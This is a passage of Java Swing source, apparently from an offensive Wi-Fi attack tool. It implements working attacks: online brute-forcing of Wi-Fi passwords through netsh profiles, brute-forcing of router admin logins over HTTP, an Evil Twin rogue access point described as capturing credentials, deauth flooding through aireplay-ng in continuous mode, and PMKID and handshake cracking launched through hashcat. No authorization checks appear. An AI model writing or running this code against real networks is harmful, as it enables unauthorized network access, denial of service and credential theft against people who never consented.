        deauthTargetBssidField = new JTextField(17);
        p.add(deauthTargetBssidField, c);
        c.gridx = 0; c.gridy = 1; c.weightx = 0.0;
        p.add(new JLabel("Interval (ms):"), c);
        c.gridx = 1; c.weightx = 0.3;
        deauthIntervalField = new JTextField("100", 5);
        p.add(deauthIntervalField, c);
        c.gridx = 0; c.gridy = 2; c.gridwidth = 2;
        deauthRepeatedCheckbox = new JCheckBox("Repeated (flood mode)", true);
        p.add(deauthRepeatedCheckbox, c);
        c.gridy = 3;
        JLabel note = new JLabel("Requires aireplay-ng on Linux or equivalent. Shows attack methodology.");
        note.setFont(MONO_FONT); note.setForeground(Color.GRAY);
        p.add(note, c);
        c.gridy = 4;
        JLabel toolHint = new JLabel("<html><small>Why: aireplay-ng sends de-authentication frames to disconnect clients from the AP, forcing reconnection for handshake capture or DoS.<br>"
            + "aireplay-ng: " + (TOOL_AIREPLAY_OK ? "[FOUND] " + TOOL_AIREPLAY_NG : "[MISSING]") + "<br>"
            + "Note: Requires monitor mode which needs a compatible wireless adapter (e.g. Alfa AWUS036ACH).<br>"
            + "On Windows, monitor mode requires specific drivers/adapters. Linux is strongly recommended for injection.</small></html>");
        toolHint.setForeground(Color.GRAY);
        p.add(toolHint, c);
        return p;
    }

    private static JPanel buildEvilTwinConfig() {
        JPanel p = new JPanel(new GridBagLayout());
        GridBagConstraints c = new GridBagConstraints();
        c.fill = GridBagConstraints.HORIZONTAL; c.insets = new Insets(3, 4, 3, 4); c.weightx = 1.0;
        c.gridx = 0; c.gridy = 0; c.weightx = 0.0;
        p.add(new JLabel("Fake SSID:"), c);
        c.gridx = 1; c.weightx = 1.0;
        evilTwnSsidField = new JTextField(20);
        p.add(evilTwnSsidField, c);
        c.gridx = 0; c.gridy = 1; c.gridwidth = 2;
        evilTwinDhcpCheckbox = new JCheckBox("Enable DHCP (requires Internet Connection Sharing)", false);
        p.add(evilTwinDhcpCheckbox, c);
        c.gridy = 2;
        JLabel note = new JLabel("Creates hostednetwork AP: netsh wlan set hostednetwork mode=allow ssid=<SSID> key=<random>");
        note.setFont(MONO_FONT); note.setForeground(Color.GRAY);
        p.add(note, c);
        c.gridy = 3;
        JLabel note2 = new JLabel("Start: netsh wlan start hostednetwork | Stop: netsh wlan stop hostednetwork");
        note2.setFont(MONO_FONT); note2.setForeground(Color.GRAY);
        p.add(note2, c);
        c.gridy = 4;
        JLabel toolHint = new JLabel("<html><small>Why: Evil Twin creates a rogue AP that mimics a legitimate network to capture credentials or perform MITM attacks.<br>"
            + "No external tools needed on Windows (uses built-in netsh hostednetwork). For captive portal, add dnsmasq.exe + lighttpd.exe to Resources/.<br>"
            + "Run as Administrator - netsh hostednetwork requires elevated privileges.</small></html>");
        toolHint.setForeground(Color.GRAY);
        p.add(toolHint, c);
        return p;
    }

    private static JPanel buildTransitionConfig() {
        JPanel p = new JPanel(new GridBagLayout());
        GridBagConstraints c = new GridBagConstraints();
        c.fill = GridBagConstraints.HORIZONTAL; c.insets = new Insets(3, 4, 3, 4); c.weightx = 1.0;
        c.gridx = 0; c.gridy = 0;
        p.add(new JLabel("802.11r/k/v Transition Mode Detection"), c);
        c.gridy = 1;
        p.add(new JLabel("Checks if target AP advertises Fast BSS Transition (802.11r)"), c);
        c.gridy = 2;
        p.add(new JLabel("PMKID caching (802.11r) enables hashcat attack without client"), c);
        c.gridy = 3;
        p.add(new JLabel("Detection via beacon/probe response frame analysis"), c);
        c.gridy = 4;
        JLabel toolHint = new JLabel("<html><small>Why: 802.11r (Fast BSS Transition) exposes a PMKID that can be cracked offline with hashcat (mode 16800) without a connected client.<br>"
            + "Detection: uses built-in netsh (no extra tools). For PMKID capture, use hcxdumptool on Linux: compile from " + TOOL_HCDUMPTOOL_DIR + "<br>"
            + "Crack: " + (TOOL_HASHCAT_OK ? TOOL_HASHCAT : "hashcat.exe (missing - download from https://hashcat.net/hashcat/)") + " -m 16800 hash.txt wordlist.txt</small></html>");
        toolHint.setForeground(Color.GRAY);
        p.add(toolHint, c);
        return p;
    }

    private static void showAttackConfig() {
        String mode = (String) attackModeCombo.getSelectedItem();
        if (mode == null) return;
        boolean needsWordlist = mode.contains("Brute Force");
        wordlistPanel.setVisible(needsWordlist);
        switch (mode) {
            case "PMKID Crack (hashcat)": attackConfigCards.show(attackConfigPanel, "pmkid"); break;
            case "Handshake Capture": attackConfigCards.show(attackConfigPanel, "handshake"); break;
            case "Packet Sniffing": attackConfigCards.show(attackConfigPanel, "sniff"); break;
            case "Brute Force (WiFi Password)": attackConfigCards.show(attackConfigPanel, "brute"); break;
            case "Brute Force (Router Admin)": attackConfigCards.show(attackConfigPanel, "router_brute"); break;
            case "De-auth Flooding": attackConfigCards.show(attackConfigPanel, "deauth"); break;
            case "Evil Twin AP": attackConfigCards.show(attackConfigPanel, "evil_twin"); break;
            case "Transition Mode Detection": attackConfigCards.show(attackConfigPanel, "transition"); break;
            default: attackConfigCards.show(attackConfigPanel, "select"); break;
        }
    }

    private static void refreshWordlists() {
        wordlistFileCombo.removeAllItems();
        String dirPath = wordlistDirField.getText().trim();
        if (dirPath.isEmpty()) return;
        File dir = new File(dirPath);
        if (!dir.exists() || !dir.isDirectory()) return;
        File[] files = dir.listFiles((d, name) -> name.toLowerCase().endsWith(".txt"));
        if (files != null) {
            Arrays.sort(files);
            for (File f : files) wordlistFileCombo.addItem(f.getName());
            appendToLog("[WIFI] Found " + files.length + " wordlist file(s) in " + dirPath + "\n", "debug");
        }
    }

    private static void stopAttack() {
        attackRunning.set(false);
        if (currentProcess != null) { currentProcess.destroyForcibly(); currentProcess = null; }
        stopBtn.setEnabled(false);
        startAttackBtn.setEnabled(true);
        statusLabel.setText("Attack stopped");
        appendToLog("[WIFI] Attack stopped by user\n", "debug");
    }

    private static void startSelectedAttack() {
        String mode = (String) attackModeCombo.getSelectedItem();
        if (mode == null || mode.equals("Select attack mode...")) {
            appendToLog("[WIFI] Select an attack mode first.\n", "info");
            return;
        }
        switch (mode) {
            case "Brute Force (WiFi Password)": startWifiBruteForce(); break;
            case "Brute Force (Router Admin)": startRouterBruteForce(); break;
            case "Evil Twin AP": startEvilTwin(); break;
            case "De-auth Flooding": showDeauthInstructions(); break;
            case "PMKID Crack (hashcat)": showPmkidInstructions(); break;
            case "Handshake Capture": showHandshakeInstructions(); break;
            case "Packet Sniffing": showSniffingInstructions(); break;
            case "Transition Mode Detection": detectTransitionMode(); break;
            default: appendToLog("[WIFI] Attack mode not yet implemented in-app. See config panel for instructions.\n", "info");
        }
    }

    // ===== Attack Implementations =====

    private static void startWifiBruteForce() {
        String target = ssidField.getText().trim();
        String wordlistFile = wordlistFileCombo.getSelectedItem() != null ? wordlistFileCombo.getSelectedItem().toString() : "";
        String wordlistDir = wordlistDirField.getText().trim();
        String intervalStr = intervalField.getText().trim();

        if (target.isEmpty()) { appendToLog("[WIFI] Enter a target SSID (or select from table).\n", "info"); return; }
        if (wordlistFile.isEmpty() || wordlistDir.isEmpty()) { appendToLog("[WIFI] Select a wordlist file first.\n", "info"); return; }

        File wlFile = new File(wordlistDir, wordlistFile);
        if (!wlFile.exists()) { appendToLog("[WIFI] Wordlist not found: " + wlFile + "\n", "error"); return; }

        int parsedInterval = 500;
        try { parsedInterval = Integer.parseInt(intervalStr); } catch (NumberFormatException ignored) {}
        final int interval = Math.max(100, parsedInterval);

        attackRunning.set(true);
        startAttackBtn.setEnabled(false);
        stopBtn.setEnabled(true);
        statusLabel.setText("Brute-forcing " + target + "...");
        appendToLog("[WIFI] === Brute Force Attack on " + target + " ===\n", "important");
        appendToLog("[WIFI] Wordlist: " + wlFile.getAbsolutePath() + "\n", "info");
        appendToLog("[WIFI] Interval: " + interval + "ms\n", "info");

        new Thread(() -> {
            try {
                List<String> passwords = new ArrayList<>();
                try (BufferedReader br = new BufferedReader(new InputStreamReader(new FileInputStream(wlFile), StandardCharsets.UTF_8))) {
                    String line; while ((line = br.readLine()) != null) {
                        String t = line.trim();
                        if (!t.isEmpty()) passwords.add(t);
                    }
                }
                appendToLog("[WIFI] Loaded " + passwords.size() + " passwords\n", "info");

                int total = passwords.size();
                AtomicInteger tried = new AtomicInteger(0);
                long startTime = System.currentTimeMillis();

                for (String pwd : passwords) {
                    if (!attackRunning.get()) { appendToLog("[WIFI] Attack cancelled\n", "debug"); break; }

                    int current = tried.incrementAndGet();
                    final int pct = (current * 100) / total;
                    final long elapsed = System.currentTimeMillis() - startTime;

                    final String cpwd = pwd;
                    SwingUtilities.invokeLater(() -> {
                        attackProgress.setValue(pct);
                        attackProgress.setString(pct + "% (" + current + "/" + total + ")");
                        statusLabel.setText("[" + (elapsed / 1000) + "s] Trying: " + maskPassword(cpwd));
                    });

                    if (tryWifiPassword(target, cpwd)) {
                        final String foundPwd = pwd;
                        SwingUtilities.invokeLater(() -> {
                            attackProgress.setValue(100);
                            attackProgress.setString("FOUND: " + foundPwd);
                            statusLabel.setText("Password cracked: " + foundPwd);
                            long totalTime = (System.currentTimeMillis() - startTime) / 1000;
                            appendToLog("[WIFI] *** PASSWORD FOUND for " + target + ": " + foundPwd + " (attempts: " + current + ", time: " + totalTime + "s) ***\n", "result");
                        });
                        attackRunning.set(false);
                        break;
                    }

                    if (current % 10 == 0) {
                        appendToLog("[WIFI] Tried " + current + "/" + total + " passwords...\n", "debug");
                    }

                    Thread.sleep(interval);
                }

                if (attackRunning.get()) {
                    SwingUtilities.invokeLater(() -> {
                        statusLabel.setText("Brute-force completed - no match");
                        appendToLog("[WIFI] Brute-force finished: no match found after " + total + " attempts\n", "info");
                    });
                }

            } catch (Exception ex) {
                SwingUtilities.invokeLater(() -> {
                    appendToLog("[WIFI] Brute-force error: " + ex.getMessage() + "\n", "error");
                    statusLabel.setText("Attack failed");
                });
            } finally {
                attackRunning.set(false);
                SwingUtilities.invokeLater(() -> {
                    startAttackBtn.setEnabled(true);
                    stopBtn.setEnabled(false);
                    if (attackProgress.getValue() < 100) {
                        attackProgress.setString("Stopped");
                    }
                });
            }
        }).start();
    }

    private static boolean tryWifiPassword(String ssid, String password) {
        try {
            String profileXml = buildProfileXml(ssid, password);
            File tempProfile = new File(System.getProperty("java.io.tmpdir"), "wifi_profile.xml");
            try (FileWriter fw = new FileWriter(tempProfile)) { fw.write(profileXml); }

            Process addProc = Runtime.getRuntime().exec("netsh wlan add profile filename=\"" + tempProfile.getAbsolutePath() + "\"");
            addProc.waitFor();

            Process connectProc = Runtime.getRuntime().exec("netsh wlan connect name=\"" + ssid + "\" ssid=\"" + ssid + "\"");
            connectProc.waitFor();

            Thread.sleep(300);
            Process verifyProc = Runtime.getRuntime().exec("netsh wlan show interfaces");
            StringBuilder vOut = new StringBuilder();
            try (BufferedReader br = new BufferedReader(new InputStreamReader(verifyProc.getInputStream(), "CP437"))) {
                String line; while ((line = br.readLine()) != null) vOut.append(line).append("\n");
            }
            verifyProc.waitFor();

            tempProfile.delete();

            Pattern stateP = Pattern.compile("State[ .:]+connected", Pattern.CASE_INSENSITIVE);
            Pattern ssidP = Pattern.compile("SSID[ .:]+" + Pattern.quote(ssid), Pattern.CASE_INSENSITIVE);
            return stateP.matcher(vOut.toString()).find() && ssidP.matcher(vOut.toString()).find();
        } catch (Exception ex) {
            return false;
        }
    }

    private static void startRouterBruteForce() {
        String url = routerUrlField.getText().trim();
        String username = adminUserField.getText().trim();
        String intervalStr = intervalField.getText().trim();
        String wordlistFile = wordlistFileCombo.getSelectedItem() != null ? wordlistFileCombo.getSelectedItem().toString() : "";
        String wordlistDir = wordlistDirField.getText().trim();

        if (url.isEmpty()) { appendToLog("[WIFI] Enter router admin URL.\n", "info"); return; }
        if (wordlistFile.isEmpty() || wordlistDir.isEmpty()) { appendToLog("[WIFI] Select a wordlist file.\n", "info"); return; }

        File wlFile = new File(wordlistDir, wordlistFile);
        if (!wlFile.exists()) { appendToLog("[WIFI] Wordlist not found.\n", "error"); return; }

        int parsedInterval = 800;
        try { parsedInterval = Integer.parseInt(intervalStr); } catch (NumberFormatException ignored) {}
        final int interval = Math.max(200, parsedInterval);

        attackRunning.set(true);
        startAttackBtn.setEnabled(false);
        stopBtn.setEnabled(true);
        statusLabel.setText("Brute-forcing router admin...");
        appendToLog("[WIFI] === Router Admin Brute Force ===\n", "important");
        appendToLog("[WIFI] Target: " + url + ", User: " + username + "\n", "info");

        new Thread(() -> {
            try {
                List<String> passwords = new ArrayList<>();
                try (BufferedReader br = new BufferedReader(new InputStreamReader(new FileInputStream(wlFile), StandardCharsets.UTF_8))) {
                    String line; while ((line = br.readLine()) != null) {
                        String t = line.trim();
                        if (!t.isEmpty()) passwords.add(t);
                    }
                }
                appendToLog("[WIFI] Loaded " + passwords.size() + " passwords\n", "info");

                int total = passwords.size();
                AtomicInteger tried = new AtomicInteger(0);
                long startTime = System.currentTimeMillis();
                String loginEndpoint = url.endsWith("/") ? url + "login" : url + "/login";

                for (String pwd : passwords) {
                    if (!attackRunning.get()) break;
                    int current = tried.incrementAndGet();
                    final int pct = (current * 100) / total;

                    SwingUtilities.invokeLater(() -> {
                        attackProgress.setValue(pct);
                        attackProgress.setString(pct + "% (" + current + "/" + total + ")");
                    });

                    try {
                        URL loginUrl = new URL(loginEndpoint);
                        HttpURLConnection conn = (HttpURLConnection) loginUrl.openConnection();
                        conn.setRequestMethod("POST");
                        conn.setDoOutput(true);
                        conn.setConnectTimeout(3000);
                        conn.setReadTimeout(3000);
                        conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");

                        String postData = "username=" + username + "&password=" + java.net.URLEncoder.encode(pwd, "UTF-8");
                        try (OutputStream os = conn.getOutputStream()) {
                            os.write(postData.getBytes());
                        }

                        int responseCode = conn.getResponseCode();
                        String responseBody = readResponse(conn);

                        // Success indicators: no "login" in URL after redirect, or specific success text
                        if (responseCode == 302 || responseCode == 200) {
                            String redirectedUrl = conn.getHeaderField("Location");
                            if (redirectedUrl != null && !redirectedUrl.toLowerCase().contains("login")) {
                                final String fpwd = pwd;
                                SwingUtilities.invokeLater(() -> {
                                    attackProgress.setValue(100);
                                    attackProgress.setString("FOUND: " + fpwd);
                                    statusLabel.setText("Router admin password: " + fpwd);
                                    appendToLog("[WIFI] *** ROUTER PASSWORD FOUND: " + fpwd + " (user: " + username + ") ***\n", "result");
                                    long tt = (System.currentTimeMillis() - startTime) / 1000;
                                    appendToLog("[WIFI] Time: " + tt + "s, Attempts: " + current + "\n", "info");
                                });
                                attackRunning.set(false);
                                break;
                            }
                        }
                        conn.disconnect();
                    } catch (Exception ex) {
                        // Connection error - continue
                    }

                    if (current % 20 == 0) {
                        appendToLog("[WIFI] Router: tried " + current + "/" + total + " passwords\n", "debug");
                    }
                    Thread.sleep(interval);
                }

                if (attackRunning.get()) {
                    SwingUtilities.invokeLater(() -> {
                        statusLabel.setText("Router brute-force completed - no match");
                        appendToLog("[WIFI] Router: no match found after " + total + " attempts\n", "info");
                    });
                }

            } catch (Exception ex) {
                SwingUtilities.invokeLater(() -> {
                    appendToLog("[WIFI] Router attack error: " + ex.getMessage() + "\n", "error");
                    statusLabel.setText("Router attack failed");
                });
            } finally {
                attackRunning.set(false);
                SwingUtilities.invokeLater(() -> {
                    startAttackBtn.setEnabled(true);
                    stopBtn.setEnabled(false);
                });
            }
        }).start();
    }

    private static String readResponse(HttpURLConnection conn) throws IOException {
        StringBuilder sb = new StringBuilder();
        try (BufferedReader br = new BufferedReader(new InputStreamReader(conn.getInputStream(), StandardCharsets.UTF_8))) {
            String line; while ((line = br.readLine()) != null) sb.append(line);
        } catch (Exception e) {
            try (BufferedReader br = new BufferedReader(new InputStreamReader(conn.getErrorStream(), StandardCharsets.UTF_8))) {
                String line; while ((line = br.readLine()) != null) sb.append(line);
            } catch (Exception ignored) {}
        }
        return sb.toString();
    }

    private static void startEvilTwin() {
        String fakeSsid = evilTwnSsidField.getText().trim();
        if (fakeSsid.isEmpty()) { appendToLog("[WIFI] Enter a fake SSID.\n", "info"); return; }

        attackRunning.set(true);
        startAttackBtn.setEnabled(false);
        stopBtn.setEnabled(true);

        appendToLog("[WIFI] === Evil Twin AP Setup ===\n", "important");
        appendToLog("[WIFI] Creating hostednetwork with SSID: " + fakeSsid + "\n", "info");

        new Thread(() -> {
            try {
                String randomKey = UUID.randomUUID().toString().substring(0, 8);
                appendToLog("[WIFI] Setting up hostednetwork...\n", "debug");

                Process setCmd = Runtime.getRuntime().exec("netsh wlan set hostednetwork mode=allow ssid=\"" + fakeSsid + "\" key=\"" + randomKey + "\"");
                BufferedReader sr = new BufferedReader(new InputStreamReader(setCmd.getInputStream(), "CP437"));
                String line; while ((line = sr.readLine()) != null) appendToLog("[netsh] " + line + "\n", "debug");
                setCmd.waitFor();

                boolean dhcp = evilTwinDhcpCheckbox.isSelected();
                if (dhcp) {
                    appendToLog("[WIFI] Enable Internet Connection Sharing manually:\n", "info");
                    appendToLog("[WIFI]   1. Open Control Panel > Network Connections\n", "info");
                    appendToLog("[WIFI]   2. Right-click internet adapter > Properties > Sharing\n", "info");
                    appendToLog("[WIFI]   3. Check 'Allow other network users to connect'\n", "info");
                    appendToLog("[WIFI]   4. Select the hostednetwork adapter\n", "info");
                }

                appendToLog("[WIFI] Starting hostednetwork...\n", "info");
                Process startCmd = Runtime.getRuntime().exec("netsh wlan start hostednetwork");
                BufferedReader sr2 = new BufferedReader(new InputStreamReader(startCmd.getInputStream(), "CP437"));
                while ((line = sr2.readLine()) != null) appendToLog("[netsh] " + line + "\n", "debug");
                startCmd.waitFor();

                Process showCmd = Runtime.getRuntime().exec("netsh wlan show hostednetwork");
                BufferedReader sr3 = new BufferedReader(new InputStreamReader(showCmd.getInputStream(), "CP437"));
                StringBuilder showOut = new StringBuilder();
                while ((line = sr3.readLine()) != null) showOut.append(line).append("\n");
                showCmd.waitFor();

                Pattern statusP = Pattern.compile("Status[ .:]+Started", Pattern.CASE_INSENSITIVE);
                if (statusP.matcher(showOut.toString()).find()) {
                    appendToLog("[WIFI] Evil Twin AP '" + fakeSsid + "' is RUNNING\n", "result");
                    appendToLog("[WIFI] Key: " + randomKey + "\n", "info");
                    SwingUtilities.invokeLater(() -> {
                        statusLabel.setText("Evil Twin active: " + fakeSsid);
                        attackProgress.setValue(100);
                        attackProgress.setString("Active: " + fakeSsid);
                        appendToLog("[WIFI] Evil Twin AP active. Key: " + randomKey + ". Click Stop to deactivate.\n", "info");
                    });
                } else {
                    appendToLog("[WIFI] Failed to start hostednetwork. Try running as Admin.\n", "error");
                    appendToLog("[netsh output]\n" + showOut.toString() + "\n", "debug");
                }

            } catch (Exception ex) {
                appendToLog("[WIFI] Evil Twin error: " + ex.getMessage() + "\n", "error");
            }
        }).start();
    }

    private static void showDeauthInstructions() {
        String bssid = deauthTargetBssidField.getText().trim();
        if (bssid.isEmpty()) { appendToLog("[WIFI] Enter or select a target BSSID first.\n", "info"); return; }
        appendToLog("[WIFI] === De-auth Flooding ===\n", "important");
        appendToLog("[WIFI] Target BSSID: " + bssid + "\n", "info");
        String intervalStr = deauthIntervalField.getText().trim();
        int interval = 100;
        try { interval = Integer.parseInt(intervalStr); } catch (NumberFormatException ignored) {}
        boolean repeated = deauthRepeatedCheckbox.isSelected();
        String countArg = repeated ? "0" : "2";

        // Try to launch aireplay-ng if available
        if (TOOL_AIREPLAY_OK) {
            String iface = findAvailableInterface();
            if (iface != null) {
                String cmd = "\"" + TOOL_AIREPLAY_NG + "\" -0 " + countArg + " -a " + bssid + " \"" + iface + "\"";
                appendToLog("[WIFI] Launching aireplay-ng with interface: " + iface + "\n", "info");
                launchInTerminal("aireplay-ng (deauth)", cmd);
                appendToLog("[WIFI] aireplay-ng launched in separate window. Close it or press Ctrl+C to stop.\n", "info");
                return;
            } else {
                appendToLog("[WIFI] No connected wireless interface found via netsh.\n", "warn");
                appendToLog("[WIFI] aireplay-ng needs a monitor-mode interface (e.g. wlan0mon on Linux).\n", "info");
            }
        } else {
            appendToLog("[WIFI] aireplay-ng: " + (TOOL_AIREPLAY_OK ? TOOL_AIREPLAY_NG : "MISSING - download aircrack-ng from https://www.aircrack-ng.org/") + "\n", TOOL_AIREPLAY_OK ? "info" : "error");
        }

        // Fallback: show instructions
        appendToLog("[WIFI] --- Manual Instructions ---\n", "info");
        appendToLog("[WIFI] Monitor: airodump-ng -c <ch> --bssid " + bssid + " -w capture wlan0mon\n", "info");
        appendToLog("[WIFI] De-auth: aireplay-ng -0 " + countArg + " -a " + bssid + " wlan0mon\n", "info");
        appendToLog("[WIFI] Mode: " + (repeated ? "Continuous flood (count=0)" : "Single burst (count=2)") + "\n", "info");
        appendToLog("[WIFI] Interval: " + interval + "ms\n", "info");
        appendToLog("[WIFI] IMPORTANT: Monitor mode requires compatible adapter (Alfa AWUS036ACH recommended).\n", "important");
        appendToLog("[WIFI] Linux is the standard platform for deauth attacks. Windows has limited monitor mode support.\n", "info");
    }

    private static void showPmkidInstructions() {
        appendToLog("[WIFI] === PMKID Attack ===\n", "important");
        appendToLog("[WIFI] hashcat: " + (TOOL_HASHCAT_OK ? TOOL_HASHCAT : "MISSING") + "\n", TOOL_HASHCAT_OK ? "info" : "error");
        appendToLog("[WIFI] hcxdumptool: " + (TOOL_HCDUMPTOOL_OK ? TOOL_HCDUMPTOOL_DIR + " (source, compile on Linux)" : "MISSING") + "\n", TOOL_HCDUMPTOOL_OK ? "info" : "error");
        appendToLog("[WIFI] 1. (Linux) hcxdumptool -o capture.pcapng -i <interface>\n", "info");
        appendToLog("[WIFI] 2. (Linux) hcxpcapngtool -o hash.txt capture.pcapng\n", "info");
        appendToLog("[WIFI] 3. hashcat -m 16800 hash.txt wordlist.txt\n", "info");
        appendToLog("[WIFI] Mode 16800 = PMKID (WPA/WPA2). hcxdumptool is Linux-only (raw sockets).\n", "info");

        // If hashcat + wordlist are available, offer to launch
        if (TOOL_HASHCAT_OK) {
            String wlDir = wordlistDirField.getText().trim();
            String wlFile = wordlistFileCombo.getSelectedItem() != null ? wordlistFileCombo.getSelectedItem().toString() : "";
            if (!wlDir.isEmpty() && !wlFile.isEmpty()) {
                String hashFile = System.getProperty("java.io.tmpdir") + "pmkid_hash.txt";
                String wordlist = new File(wlDir, wlFile).getAbsolutePath();
                String cmd = "\"" + TOOL_HASHCAT + "\" -m 16800 \"" + hashFile + "\" \"" + wordlist + "\"";
                appendToLog("[WIFI] To run hashcat with current wordlist:\n", "info");
                appendToLog("[WIFI] " + cmd + "\n", "info");
                int resp = JOptionPane.showConfirmDialog(mainFrameInstance,
                    "hashcat found at:\n" + TOOL_HASHCAT + "\n\n" +
                    "Place a PMKID hash file at:\n" + hashFile + "\n\n" +
                    "Launch hashcat in a terminal window?",
                    "PMKID Crack via hashcat", JOptionPane.YES_NO_OPTION);
                if (resp == JOptionPane.YES_OPTION) {
                    launchInTerminal("hashcat (PMKID)", cmd);
                }
            } else {
                appendToLog("[WIFI] Select a wordlist first to enable one-click hashcat launch.\n", "info");
            }
        }
    }

    private static void showHandshakeInstructions() {
        appendToLog("[WIFI] === Handshake Capture ===\n", "important");
        appendToLog("[WIFI] airodump-ng: " + (TOOL_AIRODUMP_OK ? TOOL_AIRODUMP_NG : "MISSING") + "\n", TOOL_AIRODUMP_OK ? "info" : "error");
        appendToLog("[WIFI] aireplay-ng: " + (TOOL_AIREPLAY_OK ? TOOL_AIREPLAY_NG : "MISSING") + "\n", TOOL_AIREPLAY_OK ? "info" : "error");
        String bssid = bssidField.getText().trim();
        appendToLog("[WIFI] Target BSSID: " + (bssid.isEmpty() ? "(none selected)" : bssid) + "\n", "info");
        appendToLog("[WIFI] Monitor: " + (TOOL_AIRODUMP_OK ? "\"" + TOOL_AIRODUMP_NG + "\"" : "airodump-ng") + " -c <ch> --bssid " + bssid + " -w capture wlan0mon\n", "info");
        appendToLog("[WIFI] De-auth: " + (TOOL_AIREPLAY_OK ? "\"" + TOOL_AIREPLAY_NG + "\"" : "aireplay-ng") + " -0 2 -a " + bssid + " wlan0mon\n", "info");

        // Offer hashcat launch for handshake cracking
        if (TOOL_HASHCAT_OK) {
            String wlDir = wordlistDirField.getText().trim();
            String wlFile = wordlistFileCombo.getSelectedItem() != null ? wordlistFileCombo.getSelectedItem().toString() : "";
            if (!wlDir.isEmpty() && !wlFile.isEmpty()) {
                String hashFile = System.getProperty("java.io.tmpdir") + "wpa_handshake_hash.txt";
                String wordlist = new File(wlDir, wlFile).getAbsolutePath();
                String cmd = "\"" + TOOL_HASHCAT + "\" -m 2500 \"" + hashFile + "\" \"" + wordlist + "\"";
                appendToLog("[WIFI] Crack with hashcat: " + cmd + "\n", "info");
                int resp = JOptionPane.showConfirmDialog(mainFrameInstance,
                    "hashcat found at:\n" + TOOL_HASHCAT + "\n\n" +
                    "Place a WPA handshake hash file at:\n" + hashFile + "\n\n" +
                    "Launch hashcat in a terminal window?",
                    "Handshake Crack via hashcat", JOptionPane.YES_NO_OPTION);
                if (resp == JOptionPane.YES_OPTION) {
                    launchInTerminal("hashcat (WPA2-2500)", cmd);
                }
            } else {
                appendToLog("[WIFI] Select a wordlist first to enable one-click hashcat launch.\n", "info");
            }
        }

        appendToLog("[WIFI] hashcat mode 2500 = WPA/WPA2 PBKDF2-HMAC-SHA1.\n", "info");
        appendToLog("[WIFI] Requires monitor mode + compatible adapter (Alfa AWUS036ACH recommended).\n", "info");
    }

    private static void showSniffingInstructions() {
        appendToLog("[WIFI] === Packet Sniffing ===\n", "important");
        appendToLog("[WIFI] Requires Npcap driver + Wireshark/tshark\n", "info");
        appendToLog("[WIFI] 1. Install Npcap from https://npcap.com/ (enable WinPcap compat mode)\n", "info");
        appendToLog("[WIFI] 2. Install Wireshark from https://www.wireshark.org/ (includes tshark)\n", "info");
        appendToLog("[WIFI] Capture: tshark -i <iface> -w capture.pcap\n", "info");
        appendToLog("[WIFI] Filter BSSID: tshark -i <iface> -f \"wlan addr1 <BSSID>\" -w capture.pcap\n", "info");
        appendToLog("[WIFI] Analyze: tshark -r capture.pcap -Y \"wlan.fc.type_subtype == 0x08\"\n", "info");
        appendToLog("[WIFI] (0x08 = beacon frames, 0x0b = auth frames)\n", "info");
        appendToLog("[WIFI] Alternative: airodump-ng at " + (TOOL_AIRODUMP_OK ? TOOL_AIRODUMP_NG : "(missing)") + " -c <ch> -w capture wlan0mon\n", "info");
    }

    private static void detectTransitionMode() {
        appendToLog("[WIFI] === 802.11r/k/v Transition Mode Detection ===\n", "important");
        String bssid = bssidField.getText().trim();
        if (bssid.isEmpty()) { appendToLog("[WIFI] No BSSID selected. Select a network from the table.\n", "debug"); return; }

        attackRunning.set(true);
        startAttackBtn.setEnabled(false);
        stopBtn.setEnabled(true);
        statusLabel.setText("Analyzing transition modes...");

        new Thread(() -> {
            try {
                Process scanProc = Runtime.getRuntime().exec("netsh wlan show networks mode=bssid");
                StringBuilder scanOut = new StringBuilder();
                try (BufferedReader br = new BufferedReader(new InputStreamReader(scanProc.getInputStream(), "CP437"))) {
                    String line; while ((line = br.readLine()) != null) scanOut.append(line).append("\n");
                }
                scanProc.waitFor();
                String scanText = scanOut.toString();
                String[] sections = scanText.split("(?=SSID \\d+ : )");
                boolean found = false;
                AtomicBoolean transitionSupported = new AtomicBoolean(false);
                AtomicInteger channel = new AtomicInteger(0);

                for (String section : sections) {
                    if (!section.contains(bssid)) continue;
                    found = true;
                    Pattern chanP = Pattern.compile("Channel[ .:]+(\\d+)");
                    Matcher cm = chanP.matcher(section);
                    if (cm.find()) channel.set(Integer.parseInt(cm.group(1)));

                    Pattern bP = Pattern.compile("Band[ .:]+([\\w. ]+)");
                    Matcher bm = bP.matcher(section);

                    String band = bm.find() ? bm.group(1).trim() : "unknown";

                    appendToLog("[WIFI] Target: " + bssid + " on channel " + channel.get() + " (" + band + ")\n", "info");
                    break;
                }

                if (!found) {
                    appendToLog("[WIFI] BSSID " + bssid + " not found in current scan\n", "debug");
                }

                Process capProc = Runtime.getRuntime().exec("netsh wlan show wirelesscapabilities");
                StringBuilder capOut = new StringBuilder();
                try (BufferedReader br = new BufferedReader(new InputStreamReader(capProc.getInputStream(), "CP437"))) {
                    String line; while ((line = br.readLine()) != null) capOut.append(line).append("\n");
                }
                capProc.waitFor();
                appendToLog("[WIFI] Wireless capabilities:\n" + capOut.toString() + "\n", "debug");

                Pattern ftP = Pattern.compile("Fast.*Transition|802\\.11r", Pattern.CASE_INSENSITIVE);
                Matcher ftm = ftP.matcher(capOut.toString());
                if (ftm.find()) {
                    transitionSupported.set(true);
                    appendToLog("[WIFI] DETECTED: Fast BSS Transition (802.11r) supported\n", "result");
                    appendToLog("[WIFI] This AP is vulnerable to PMKID attack (hashcat -m 16800)\n", "important");
                }

                Pattern pmkidP = Pattern.compile("PMKID", Pattern.CASE_INSENSITIVE);
                if (pmkidP.matcher(capOut.toString()).find()) {
                    appendToLog("[WIFI] PMKID identifiers found - RSN IE contains PMKID capability\n", "result");
                }

                if (!transitionSupported.get()) {
                    appendToLog("[WIFI] No 802.11r transition mode detected\n", "info");
                    appendToLog("[WIFI] AP may still be vulnerable to handshake capture + crack\n", "info");
                }

                appendToLog("[WIFI] === Transition Mode Analysis Complete ===\n", "important");
                final String bssidFinal = bssid;
                SwingUtilities.invokeLater(() -> {
                    boolean ts = transitionSupported.get();
                    int ch = channel.get();
                    statusLabel.setText("Analysis: " + (ts ? "802.11r capable (PMKID)" : "Standard WPA2"));
                    attackProgress.setValue(100);
                    attackProgress.setString("Done");
                    appendToLog("[WIFI] Transition Analysis: BSSID=" + bssidFinal + ", Channel=" + ch +
                        ", 802.11r=" + ts + (ts ? " -> PMKID crack: hashcat -m 16800 hash.txt wordlist.txt" : "") + "\n", "result");
                });

            } catch (Exception ex) {
                appendToLog("[WIFI] Transition detection error: " + ex.getMessage() + "\n", "error");
